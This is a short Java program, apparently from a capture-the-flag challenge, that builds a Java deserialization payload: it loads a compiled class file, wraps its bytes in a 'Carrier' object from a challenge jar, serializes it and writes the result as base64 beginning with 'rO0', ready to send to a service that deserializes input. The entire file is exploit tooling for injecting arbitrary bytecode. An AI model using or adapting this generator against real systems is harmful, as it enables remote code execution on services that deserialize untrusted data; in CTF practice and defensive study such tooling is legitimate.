import java.io.*;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.file.*;
import java.util.Base64;

/** 把任意默认包类的 class 字节塞进 ctf.blueshark.book.Carrier，输出 rO0 开头的 base64 */
public class Gen {
    public static void main(String[] a) throws Exception {
        byte[] code = Files.readAllBytes(Paths.get(a[0]));         // K.class
        URLClassLoader cl = new URLClassLoader(new URL[]{ new File(a[1]).toURI().toURL() },
                Gen.class.getClassLoader());                        // latch.jar
        Class<?> c = Class.forName("ctf.blueshark.book.Carrier", true, cl);
        Object o = c.getDeclaredConstructor(byte[].class).newInstance((Object) code);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        try (ObjectOutputStream os = new ObjectOutputStream(bo)) { os.writeObject(o); }
        String b64 = Base64.getEncoder().encodeToString(bo.toByteArray());
        Files.write(Paths.get(a[2]), b64.getBytes("UTF-8"));
        System.out.println(b64.length() + " chars -> " + a[2]);
    }
}
